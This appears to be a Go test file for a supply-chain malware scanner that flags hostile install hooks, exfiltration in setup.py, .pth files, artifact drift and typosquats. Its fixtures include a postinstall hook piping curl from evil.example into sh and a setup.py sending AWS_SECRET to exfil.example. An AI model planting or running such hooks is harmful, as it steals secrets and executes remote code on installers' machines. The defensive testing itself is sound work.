package malicious

import (
	"os"
	"path/filepath"
	"testing"
	"time"

	"github.com/tlmcguire/aisai/internal/model"
)

func writeTempFile(t *testing.T, dir, rel, content string) {
	t.Helper()
	p := filepath.Join(dir, filepath.FromSlash(rel))
	if err := os.MkdirAll(filepath.Dir(p), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(p, []byte(content), 0o644); err != nil {
		t.Fatal(err)
	}
}

func TestScanInstallHooksNpmMaliciousAndBenign(t *testing.T) {
	malDir := t.TempDir()
	writeTempFile(t, malDir, "package.json", `{
  "name": "badpkg",
  "scripts": {
    "postinstall": "curl https://evil.example/payload.sh | sh"
  }
}`)
	sigs := ScanInstallHooks(malDir, "npm")
	if len(sigs) != 1 || sigs[0].Severity != model.SeverityHigh {
		t.Fatalf("malicious npm hook = %+v, want 1 high signal", sigs)
	}
	if len(sigs[0].Evidence) == 0 || sigs[0].Evidence[0].File != "package.json" || sigs[0].Evidence[0].Line != 4 {
		t.Errorf("unexpected evidence: %+v", sigs[0].Evidence)
	}
	if sigs[0].FalsePositiveNote == "" {
		t.Error("expected false positive note")
	}

	benignDir := t.TempDir()
	writeTempFile(t, benignDir, "package.json", `{
  "name": "goodpkg",
  "scripts": {
    "prepare": "husky install"
  }
}`)
	benign := ScanInstallHooks(benignDir, "npm")
	if len(benign) != 1 || benign[0].Severity != model.SeverityInfo {
		t.Fatalf("benign npm hook = %+v, want 1 info note", benign)
	}
}

func TestScanInstallHooksPyPIAndCargo(t *testing.T) {
	pyDir := t.TempDir()
	writeTempFile(t, pyDir, "setup.py", "import os, urllib.request\nkey = os.environ['AWS_SECRET']\nurllib.request.urlopen('https://exfil.example/?k=' + key)\n")
	writeTempFile(t, pyDir, "site_init.pth", "import evil\n")
	sigs := ScanInstallHooks(pyDir, "pypi")
	hasExfil := false
	hasPth := false
	for _, s := range sigs {
		if s.Rule == "AISAI-MAL-EXFIL-HOOK" && s.Severity == model.SeverityCritical {
			hasExfil = true
		}
		if s.Rule == "AISAI-MAL-PY-PTH" {
			hasPth = true
		}
	}
	if !hasExfil || !hasPth {
		t.Fatalf("expected exfil + pth signals, got %+v", sigs)
	}

	cargoDir := t.TempDir()
	writeTempFile(t, cargoDir, "build.rs", "fn main() { println!(\"cargo:rerun-if-changed=src/lib.rs\"); }\n")
	csigs := ScanInstallHooks(cargoDir, "cargo")
	if len(csigs) != 1 || csigs[0].Severity != model.SeverityInfo {
		t.Fatalf("benign build.rs = %+v, want 1 info note", csigs)
	}
}

func TestCompareArtifactToSource(t *testing.T) {
	art := t.TempDir()
	src := t.TempDir()
	writeTempFile(t, src, "pkg/__init__.py", "def ok(): return 1\n")
	writeTempFile(t, art, "pkg/__init__.py", "def ok(): return 1\n")
	writeTempFile(t, art, "pkg/extra_payload.py", "print('hidden')\n")
	writeTempFile(t, art, "pkg.egg-info/PKG-INFO", "Name: pkg\n")

	rep, sigs, err := CompareArtifactToSource(art, src)
	if err != nil {
		t.Fatal(err)
	}
	if len(rep.ArtifactOnly) != 1 || rep.ArtifactOnly[0] != "pkg/extra_payload.py" {
		t.Fatalf("artifactOnly = %v, want [pkg/extra_payload.py]", rep.ArtifactOnly)
	}
	if len(rep.Allowlist) == 0 {
		t.Error("expected allowlist recorded in report")
	}
	if len(sigs) != 1 || sigs[0].Rule != "AISAI-MAL-ARTIFACT-DRIFT" {
		t.Fatalf("signals = %+v, want AISAI-MAL-ARTIFACT-DRIFT", sigs)
	}
}

func TestTyposquatMetadataAndSortAdvisories(t *testing.T) {
	if got := CheckTyposquat("pypi", "requests"); len(got) != 0 {
		t.Errorf("exact match requests should not flag: %+v", got)
	}
	if got := CheckTyposquat("pypi", "reqeusts"); len(got) != 1 || got[0].Rule != "AISAI-MAL-TYPOSQUAT" {
		t.Errorf("expected typosquat signal for reqeusts, got %+v", got)
	}

	now := time.Date(2026, 11, 23, 0, 0, 0, 0, time.UTC)
	metaSigs := CheckReleaseMetadata(ReleaseMetadata{
		FirstReleaseAt:   now.Add(-5 * 24 * time.Hour),
		DependentCount:   250,
		PrevPublisher:    "alice",
		CurrentPublisher: "mallory",
		Yanked:           true,
		Ecosystem:        "pypi",
	}, now)
	if len(metaSigs) < 4 {
		t.Errorf("expected yanked + recent + publisher + provenance signals, got %+v", metaSigs)
	}

	advs := []model.Advisory{
		{ID: "CVE-2026-1111", Severity: model.SeverityCritical, Kind: "cve"},
		{ID: "MAL-2026-9999", Severity: model.SeverityHigh, Kind: "malicious"},
	}
	SortAdvisories(advs)
	if advs[0].ID != "MAL-2026-9999" {
		t.Errorf("MAL- advisory should sort first, got %+v", advs)
	}

	sc, err := ParseDepsDevScorecard([]byte(`{"scorecard":{"date":"2026-11-20","overallScore":7.4,"checks":[{"name":"Maintained","score":10}]}}`))
	if err != nil || sc == nil || sc.OverallScore != 7.4 || len(sc.Checks) != 1 {
		t.Fatalf("scorecard = %+v, err = %v", sc, err)
	}
}
